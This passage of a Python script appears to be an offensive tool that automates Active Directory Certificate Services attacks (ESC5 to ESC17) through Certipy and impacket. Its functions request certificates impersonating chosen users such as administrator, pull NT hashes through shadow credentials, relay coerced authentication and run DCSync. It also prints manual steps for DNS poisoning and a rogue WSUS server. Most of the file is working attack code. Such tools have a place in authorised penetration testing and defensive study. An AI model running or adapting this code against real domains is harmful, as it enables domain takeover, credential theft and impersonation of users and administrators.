    print(f"{msg}{ca_cmd}{reset}")
    print(f"{cyan}[+] Enabling SubCA template{reset}")
    subprocess.call(ca_cmd, shell=True)

    # Add officer rights
    ca1_cmd = add_proxy_opts(f"{CERTIPY} ca -u '{username}@{domain}' {certipy_cred} -ca {ca} -target {target} -add-officer {username}")
    print(f"{msg}{ca1_cmd}{reset}")
    print(f"{cyan}[+] Adding {username} as officer to {ca}{reset}")
    subprocess.call(ca1_cmd, shell=True)

    # Get victim SID
    sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} read")
    print(f"{msg} Getting victim SID with: {cyan}{sid_cmd} {reset}")
    sid = get_sid_from_command(sid_cmd)

    if sid:
        print(f"{green}[*] Victim SID is: {red}{sid} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for victim user {victim} {reset}")
        return

    sid_cmd_username = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {username} read")
    print(f"{msg} Getting {username} SID with: {cyan}{sid_cmd_username} {reset}")
    sid_user = get_sid_from_command(sid_cmd_username)

    if sid_user:
        print(f"{green}[*] Your SID is: {red}{sid_user} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for user {username} {reset}")
        return

    ca1_req = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -ca {ca} -dc-ip {ip} -template 'SubCA' -upn {victim} -sid {sid}")
    print(f"{msg}{ca1_req}{reset}")
    subprocess.call(ca1_req, shell=True)

    # Request cert, auto handle private key + parse Request ID
    request_id, key_file = run_cert_request_auto(ca, "SubCA", victim)

    if request_id:
        # Issue request
        ca_cmd2 = add_proxy_opts(f"{CERTIPY} ca -u '{username}@{domain}' {certipy_cred} -ca {ca} -dc-ip {ip} -target {target} -issue-request {request_id}")
        print(f"{msg}{ca_cmd2}{reset}")
        subprocess.call(ca_cmd2, shell=True)

        # Retrieve issued certificate
        req_retrieve = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -ca {ca} -target {target} -retrieve {request_id} -dc-ip {ip}")
        print(f"{msg}{req_retrieve}{reset}")
        subprocess.call(req_retrieve, shell=True)
    else:
        print(f"{red}[-] Cannot issue or retrieve without request ID!{reset}")

    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {victim}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg}: {cyan}{a_cmd} {reset}")
    subprocess.call(a_cmd, shell=True)

def run_esc8(ca):
    print(f"{red}[!] Running certipy as sudo -E user due to relay listening{reset}")
    relay_tmpl = args.relay_template
    print(f"{green}[*] Using relay template: {cyan}{relay_tmpl}{reset}")

    target_ip = input(f"{cyan}[?] ADCS Endpoint IP (web enrollment host): {reset}").strip()
    coerce_ip = input(f"{cyan}[?] IP of machine being coerced (default: {ip}): {reset}").strip() or ip

    subject_dn = resolve_machine_subject(coerce_ip)
    target_url = normalize_relay_target(target_ip, scheme="http")

    print(f"\n{red}[!] In another shell, run coercion against {coerce_ip}:")
    print(f"    nxc smb {coerce_ip} -u {username} -p '<pass>' -M coerce_plus -o LISTENER=<your_ip> ALWAYS=true{reset}\n")

    relay_cmd = f"sudo -E {CERTIPY} relay -target {target_url} -template {relay_tmpl} -ca {ca}"
    if subject_dn:
        relay_cmd += f" -subject '{subject_dn}'"
    print(f"{msg}{relay_cmd}{reset}")

    proc = subprocess.Popen(relay_cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    pfx_file = None
    for line in proc.stdout:
        print(line.strip())
        match = re.search(r"Saved certificate and private key to '(.+\.pfx)'", line)
        if match:
            pfx_file = match.group(1)

    proc.wait()

    if pfx_file:
        print(f"{green}[+] Detected saved PFX file: {pfx_file}{reset}")
        a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {pfx_file}")
        print(f"{msg}{a_cmd}{reset}")
        subprocess.call(a_cmd, shell=True)
    else:
        print(f"{red}[-] Could not detect saved PFX file in certipy relay output. Please check manually.{reset}")

def run_esc9(template, ca):
    q = input(f"{cyan}[?] ESC9 requires DACLEDIT from shutdownrepo. The newest Kali does come with it, but older versions does not and needs to be installed, contine (y/n):{reset} ")
    if q != "y":
        print(f"{red}Exiting")
        quit()

    print(f"{green}[!] Verifying {red}{username}{green} has full control over {red}{victim}{green}, this is needed for ESC9, read output, if {username} does not have full control ESC9 will not work{reset}")
    if use_kerberos:
        dacl_cmd = f"dacledit.py -action read -dc-ip {ip} {domain}/{username} -k -no-pass -principal {username} -target {victim}"
    elif hashes:
        dacl_cmd = f"dacledit.py -action read -dc-ip {ip} {domain}/{username} -hashes {hashes} -principal {username} -target {victim}"
    else:
        dacl_cmd = f"dacledit.py -action read -dc-ip {ip} {domain}/{username}:{password} -principal {username} -target {victim}"
    print(f"{msg} DACLedit with: {cyan}{dacl_cmd} {reset}")
    subprocess.call(dacl_cmd, shell=True)

    sha_cmd = add_proxy_opts(f"{CERTIPY} shadow auto -u '{username}@{domain}' {certipy_cred} -account {victim}")
    print(f"{msg} {cyan}{sha_cmd} {reset}")
    proc = subprocess.Popen(sha_cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    nt_hash = None
    for line in proc.stdout:
        print(line.strip())
        m = re.search(r"NT hash for '.*?': ([0-9a-fA-F]{32})", line)
        if m:
            nt_hash = m.group(1)
    proc.wait()

    if nt_hash:
        print(f"{green}[+] Extracted NT hash: {red}{nt_hash}{reset}")
    else:
        print(f"{red}[-] Failed to extract NT hash{reset}")
        return None

    # Continue using nt_hash here
    victim2 = input(f"{cyan}[?] Which user would you like to exploit (ex: administrator): {reset}")

    up_cmd = add_proxy_opts(f"{CERTIPY} account update -u '{username}@{domain}' {certipy_cred} -user {victim} -upn '{victim2}@{domain}'")
    print(f"{msg}: {cyan}{up_cmd} {reset}")
    subprocess.call(up_cmd, shell=True)
    print(f"{green}[+] We have updated {red}{victim}{green} UPN to be {red}{victim2}{green} UPN, this will be cleaned up at the end{reset}")

    req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{victim}@{domain}' -hashes {nt_hash} -ca {ca} -template {template}")
    print(f"{msg}: {cyan}{req_cmd} {reset}")
    subprocess.call(req_cmd, shell=True)

    rev_cmd = add_proxy_opts(f"{CERTIPY} account update -u '{username}@{domain}' {certipy_cred} -user {victim} -upn '{victim}@{domain}'")
    print(f"{msg}: {cyan}{rev_cmd} {reset}")
    subprocess.call(rev_cmd, shell=True)
    print(f"{green}[+] Account permissions normal again for {red}{victim}{green} and {red}{victim2}{reset}")

    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {victim2}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg}: {cyan}{a_cmd} {reset}")
    subprocess.call(a_cmd, shell=True)

    return nt_hash

def run_esc10():
    print(f"{green}[+] For this to work The StrongCertificateBindingEnforcement registry key needs to be set to {red}0{green}. However, as a normal user we cannot look at the registry key. This means we would just have to try the exploit{reset}")
    print(f"{green}[+] We also need full control over {red}{victim}{green} with {username}")
    sha_cmd = add_proxy_opts(f"{CERTIPY} shadow auto -u '{username}@{domain}' {certipy_cred} -account {victim}")
    print(f"{msg}: {cyan}{sha_cmd} {reset}")
    proc = subprocess.Popen(sha_cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    nt_hash = None
    for line in proc.stdout:
        print(line.strip())
        m = re.search(r"NT hash for '.*?': ([0-9a-fA-F]{32})", line)
        if m:
            nt_hash = m.group(1)
    proc.wait()

    if nt_hash:
        print(f"{green}[+] Extracted NT hash: {red}{nt_hash}{reset}")
    else:
        print(f"{red}[-] Failed to extract NT hash{reset}")
        return None

    victim2 = input(f"{cyan}[?] Which user would you like to drop the hash for (ex: administrator): {reset}")
    up_cmd = add_proxy_opts(f"{CERTIPY} account update -u '{username}@{domain}' {certipy_cred} -user {victim} -upn '{victim2}@{domain}'")
    print(f"{msg}: {cyan}{up_cmd} {reset}")
    subprocess.call(up_cmd, shell=True)
    print(f"{green}[+] We have updated {red}{victim}{green} UPN to be {red}{victim2}{green} UPN, this will be cleaned up at the end{reset}")

    req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{victim}@{domain}' -hashes {nt_hash} -ca {ca} -template user")
    print(f"{msg}: {cyan}{req_cmd} {reset}")
    subprocess.call(req_cmd, shell=True)

    rev_cmd = add_proxy_opts(f"{CERTIPY} account update -u '{username}@{domain}' {certipy_cred} -user {victim} -upn '{victim}@{domain}'")
    print(f"{msg}: {cyan}{rev_cmd} {reset}")
    subprocess.call(rev_cmd, shell=True)
    print(f"{green}[+] Account permissions normal again for {red}{victim}{green} and {red}{victim2}{reset}")

    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {victim2}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg}: {cyan}{a_cmd} {reset}")
    subprocess.call(a_cmd, shell=True)

def run_esc10_2():
    print(f"{green}[+] For this to work The CertificateMappingMethods needs to be set to {red}0x4{green}. However, as a normal user we cannot look at the registry key. This means we would just have to try the exploit{reset}")
    print(f"{green}[+] We also need full control over {red}{victim}{green} with {username}")
    sha_cmd = add_proxy_opts(f"{CERTIPY} shadow auto -u '{username}@{domain}' {certipy_cred} -account {victim}")
    print(f"{msg} {cyan}{sha_cmd} {reset}")
    proc = subprocess.Popen(sha_cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    nt_hash = None
    for line in proc.stdout:
        print(line.strip())
        m = re.search(r"NT hash for '.*?': ([0-9a-fA-F]{32})", line)
        if m:
            nt_hash = m.group(1)
    proc.wait()

    if nt_hash:
        print(f"{green}[+] Extracted NT hash: {red}{nt_hash}{reset}")
    else:
        print(f"{red}[-] Failed to extract NT hash{reset}")
        return None
    nx = f"nxc smb {ip}"
    subprocess.call(nx, shell=True)
    victim1 = input(f"{cyan}[?] What user do you want to impersonate (ex: administrator): {reset}")
    imp_cmd = add_proxy_opts(f"{CERTIPY} account update -u '{username}@{domain}' {certipy_cred} -user {victim} -upn {victim1}")
    print(f"{msg} {cyan}{imp_cmd}{reset}")
    subprocess.call(imp_cmd, shell=True)
    req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{victim}@{domain}' -hashes {nt_hash} -ca {ca} -template user")
    print(f"{msg} {cyan}{req_cmd} {reset}")
    subprocess.call(req_cmd, shell=True)
    up_cmd = add_proxy_opts(f"{CERTIPY} account update -u '{username}@{domain}' {certipy_cred} -user {victim} -upn {victim}")
    print(f"{msg} {cyan}{up_cmd} {reset}")
    subprocess.call(up_cmd, shell=True)
    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {victim1}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg} {cyan}{a_cmd} {reset}")
    subprocess.call(a_cmd, shell=True)

def run_esc11(ca):
    print(f"{red}[!] Running certipy as sudo -E user due to relay listening{reset}")
    relay_tmpl = args.relay_template
    print(f"{green}[*] Using relay template: {cyan}{relay_tmpl}{reset}")

    target_ip = input(f"{cyan}[?] ADCS Endpoint IP (RPC enrollment host): {reset}").strip()
    coerce_ip = input(f"{cyan}[?] IP of machine being coerced (default: {ip}): {reset}").strip() or ip

    subject_dn = resolve_machine_subject(coerce_ip)
    target_url = normalize_relay_target(target_ip, scheme="rpc")

    print(f"\n{red}[!] In another shell, run coercion against {coerce_ip}:")
    print(f"    nxc smb {coerce_ip} -u {username} -p '<pass>' -M coerce_plus -o LISTENER=<your_ip> ALWAYS=true{reset}\n")

    relay_cmd = f"sudo -E {CERTIPY} relay -target {target_url} -template {relay_tmpl} -ca {ca}"
    if subject_dn:
        relay_cmd += f" -subject '{subject_dn}'"
    print(f"{msg}{relay_cmd}{reset}")

    proc = subprocess.Popen(relay_cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    pfx_file = None
    for line in proc.stdout:
        print(line.strip())
        match = re.search(r"Saved certificate and private key to '(.+\.pfx)'", line)
        if match:
            pfx_file = match.group(1)

    proc.wait()

    if pfx_file:
        print(f"{green}[+] Detected saved PFX file: {pfx_file}{reset}")
        a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {pfx_file}")
        print(f"{msg}{a_cmd}{reset}")
        subprocess.call(a_cmd, shell=True)
    else:
        print(f"{red}[-] Could not detect saved PFX file in certipy relay output. Please check manually.{reset}")

def run_esc13(template, ca):
    print(f"{green}[*] Running ESC13 attack using Template: {template}, CA: {ca}{reset}")
    print(f"{yellow}[!] ESC13: Issuance policy linked to privileged group — cert grants group membership via TGT{reset}")

    req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -ca {ca} -target {target} -dc-ip {ip} -template {template} -key-size 4096")
    print(f"{msg} {cyan}{req_cmd}{reset}")
    subprocess.call(req_cmd, shell=True)

    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {username}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg} {cyan}{a_cmd}{reset}")
    subprocess.call(a_cmd, shell=True)

    dc_fqdn = input(f"{cyan}[?] DC FQDN for DCSync (e.g., NOVA.orion.local): {reset}")
    print(f"{green}[+] TGT includes linked group's SID — running DCSync{reset}")

    os.environ["KRB5CCNAME"] = f"{username}.ccache"
    print(f"{green}[+] Set KRB5CCNAME={username}.ccache{reset}")

    dcsync_cmd = f"impacket-secretsdump -k -no-pass -dc-ip {ip} -just-dc-user {victim} '{domain}/{username}@{dc_fqdn}'"
    print(f"{msg} {cyan}{dcsync_cmd}{reset}")
    subprocess.call(dcsync_cmd, shell=True)

def run_esc15(template, ca):
    print(f"{green}[*] Running ESC15 attack using Template: {template}, CA: {ca}{reset}")
    print(f"{yellow}[!] ESC15: V1 schema template — injecting Client Auth application policy (CVE-2024-49019){reset}")

    sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} read")
    print(f"{msg} Getting victim SID with: {cyan}{sid_cmd}{reset}")
    sid = get_sid_from_command(sid_cmd)

    if sid:
        print(f"{green}[*] Victim SID is: {red}{sid}{reset}")
    else:
        print(f"{red}[-] Failed to extract SID for victim user {victim}{reset}")
        return

    req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -ca {ca} -target {target} -dc-ip {ip} -template {template} -upn {victim} -sid {sid} -application-policies 1.3.6.1.5.5.7.3.2")
    print(f"{msg} {cyan}{req_cmd}{reset}")
    subprocess.call(req_cmd, shell=True)

    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {victim}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg} {cyan}{a_cmd}{reset}")
    subprocess.call(a_cmd, shell=True)

def run_esc16(ca):
    print(f"{green}[*] Running ESC16 attack using CA: {ca}{reset}")
    print(f"{yellow}[!] ESC16: SID extension disabled globally — UPN mapping abuse from any template{reset}")

    sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} read")
    print(f"{msg} Getting victim SID with: {cyan}{sid_cmd}{reset}")
    sid = get_sid_from_command(sid_cmd)

    if sid:
        print(f"{green}[*] Victim SID is: {red}{sid}{reset}")
    else:
        print(f"{red}[-] Failed to extract SID for victim user {victim}{reset}")
        return

    req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -ca {ca} -target {target} -dc-ip {ip} -template User -upn {victim} -sid {sid}")
    print(f"{msg} {cyan}{req_cmd}{reset}")
    subprocess.call(req_cmd, shell=True)

    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {victim}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg} {cyan}{a_cmd}{reset}")
    subprocess.call(a_cmd, shell=True)

def run_esc17(template, ca):
    print(f"{green}[*] Running ESC17 attack using Template: {template}, CA: {ca}{reset}")
    print(f"{yellow}[!] ESC17: Server Auth + Enrollee Supplies Subject — requesting server cert for impersonation{reset}")

    dns_name = input(f"{cyan}[?] DNS hostname to impersonate (e.g., wsus.orion.local): {reset}")

    req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -ca {ca} -target {target} -dc-ip {ip} -template {template} -dns {dns_name}")
    print(f"{msg} {cyan}{req_cmd}{reset}")
    subprocess.call(req_cmd, shell=True)

    pfx_base = dns_name.split(".")[0]
    print(f"\n{green}[+] Extracting cert and key from {pfx_base}.pfx{reset}")

    cert_cmd = f"{CERTIPY} cert -pfx {pfx_base}.pfx -nokey -out {pfx_base}.crt"
    key_cmd = f"{CERTIPY} cert -pfx {pfx_base}.pfx -nocert -out {pfx_base}.key"
    print(f"{msg} {cyan}{cert_cmd}{reset}")
    subprocess.call(cert_cmd, shell=True)
    print(f"{msg} {cyan}{key_cmd}{reset}")
    subprocess.call(key_cmd, shell=True)

    print(f"\n{green}[+] Next steps (manual):{reset}")
    print(f"{yellow}  1. Download the CA cert:{reset}")
    print(f"{cyan}     curl -sk 'http://{target}/CertEnroll/<DC_DNS>_{ca}.crt' -o ca.crt{reset}")
    print(f"{cyan}     openssl x509 -in ca.crt -inform DER -out ca.pem -outform PEM{reset}")
    print(f"{cyan}     cat {pfx_base}.crt ca.pem > {pfx_base}-fullchain.crt{reset}")
    print(f"{yellow}  2. Poison DNS (point {dns_name} to your IP):{reset}")
    print(f"{cyan}     kinit {username}@{domain.upper()}{reset}")
    print(f"{cyan}     nsupdate -g <<EOF{reset}")
    print(f"{cyan}     server {ip}{reset}")
    print(f"{cyan}     zone {domain}{reset}")
    print(f"{cyan}     update add {dns_name} 300 A <YOUR_IP>{reset}")
    print(f"{cyan}     send{reset}")
    print(f"{cyan}     EOF{reset}")
    print(f"{yellow}  3. Launch rogue server (e.g., for WSUS):{reset}")
    print(f"{cyan}     sudo wsuks --serve-only --WSUS-Server {dns_name} --tls-cert {pfx_base}-fullchain.crt --tls-cert-key {pfx_base}.key -t {target} -c '<cmd>' -I <iface>{reset}")
    print(f"{yellow}  4. Cleanup DNS when done:{reset}")
    print(f"{cyan}     nsupdate -g <<EOF{reset}")
    print(f"{cyan}     server {ip}{reset}")
    print(f"{cyan}     zone {domain}{reset}")
    print(f"{cyan}     update delete {dns_name} A{reset}")
    print(f"{cyan}     send{reset}")
    print(f"{cyan}     EOF{reset}")

def main():
    # Handle ESC10 separately
    if ten:
        q = input(f"{cyan}[?] Which ESC10 option? CertificateMappingMethods(c) / StrongCertificateBindingEnforcement(s) / Both(b): {reset}")
        if q == "c":
            run_esc10_2()
        elif q == "s":
            run_esc10()
        elif q == "b":
            run_esc10_2()
            run_esc10()
        else:
            print(f"{red}[-] Invalid choice. Exiting.{reset}")
        return

    # Handle --revert logic
    if args.revert:
        vuln_file = args.certipyfile if args.certipyfile else run_certipy_find()
        templates, _, _ = parse_find_output(vuln_file)

        # Search for template matching args.templ
        matched = next((t for t in templates if t["template"].lower() == args.templ.lower()), None)
        if not matched:
            print(f"{red}[-] Template {args.templ} not found in find output. Exiting.{reset}")
            return

        print(f"{green}[+] Found template {args.templ}, reverting...{reset}")
        revert_esc4(matched["template"], matched["ca"], args.json)
        return

    # Run certipy find and parse output (or reuse existing file with -c)
    vuln_file = args.certipyfile if args.certipyfile else run_certipy_find()
    templates, ca_vulns, ca_name = parse_find_output(vuln_file)

    if five:
    # Check if certipy find returned a CA name (even if no templates were found)
        if ca_name:
            template_name = "SubCA"
        else:
            # If ca_name wasn't found, ask the user
            print(f"{yellow}[!] No CA name found from certipy find.{reset}")
            ca_name = input(f"{cyan}[?] Enter CA name to use for ESC5: {reset}")
            template_name = "SubCA"
        
        run_esc5(template_name, ca_name)
        return  # stop after ESC5 if you don't want further processing

    # Handle CA-level ESCs first
    if ca_vulns:
        print(f"\n{green}[+] Found CA-level vulnerabilities: {', '.join(ca_vulns)}{reset}")
        for idx, esc in enumerate(ca_vulns, 1):
            print(f"[{idx}] {esc} - {describe_esc(esc)}")
    
        while True:
            esc_choice = input(f"\n{cyan}[?] Do you want to exploit a CA-level ESC? Enter number or 'n' to skip: {reset}")
            if esc_choice.lower() == 'n':
                break
            if esc_choice.isdigit() and 1 <= int(esc_choice) <= len(ca_vulns):
                chosen_ca_esc = ca_vulns[int(esc_choice) - 1]
    
                if chosen_ca_esc == "ESC6":
                    run_esc6(ca_name)
                elif chosen_ca_esc == "ESC7":
                    run_esc7(ca_name)
                elif chosen_ca_esc == "ESC8":
                    run_esc8(ca_name)
                elif chosen_ca_esc == "ESC11":
                    run_esc11(ca_name)
                elif chosen_ca_esc == "ESC16":
                    run_esc16(ca_name)
                else:
                    print(f"{red}[-] No exploit logic written for {chosen_ca_esc}{reset}")
                break
            else:
                print(f"{red}[-] Invalid choice. Try again.{reset}")

    # Handle template-level ESCs
    if not templates:
        print(f"{yellow}[!] No vulnerable templates found. Exiting.{reset}")
        return

    selected_template, selected_esc = choose_template_and_esc(templates)
    if not selected_template or not selected_esc:
        print(f"{red}[-] No selection made. Exiting.{reset}")
        return

    template_name = selected_template["template"]
    ca_name = selected_template["ca"]

    if selected_esc == "ESC1":
        run_esc1(template_name, ca_name)
    elif selected_esc == "ESC2":
        q = input(f"{yellow}[?] ESC2 can be exploited 2 ways: ESC1-style(e), on-behalf-of(o), or both(b). Choose (e/o/b): {reset}")
        if q == "e":
            run_esc2_1(template_name, ca_name)
        elif q == "o":
            run_esc2(template_name, ca_name)
        elif q == "b":
            print(f"{msg}[*] Running ESC2 ESC1-style first...{reset}")
            run_esc2_1(template_name, ca_name)
            print(f"{msg}[*] Running ESC2 on-behalf-of next...{reset}")
            run_esc2(template_name, ca_name)
        else:
            print(f"{red}[-] Invalid selection for ESC2.{reset}")
    elif selected_esc == "ESC3":
        run_esc3(template_name, ca_name)
    elif selected_esc == "ESC4":
        run_esc4(template_name, ca_name)
    elif selected_esc == "ESC9":
        run_esc9(template_name, ca_name)
    elif selected_esc == "ESC13":
        run_esc13(template_name, ca_name)
    elif selected_esc == "ESC15":
        run_esc15(template_name, ca_name)
    elif selected_esc == "ESC17":
        run_esc17(template_name, ca_name)
    else:
        print(f"{yellow}[!] Unsupported ESC selected: {selected_esc}{reset}")

if __name__ == "__main__":
    main()
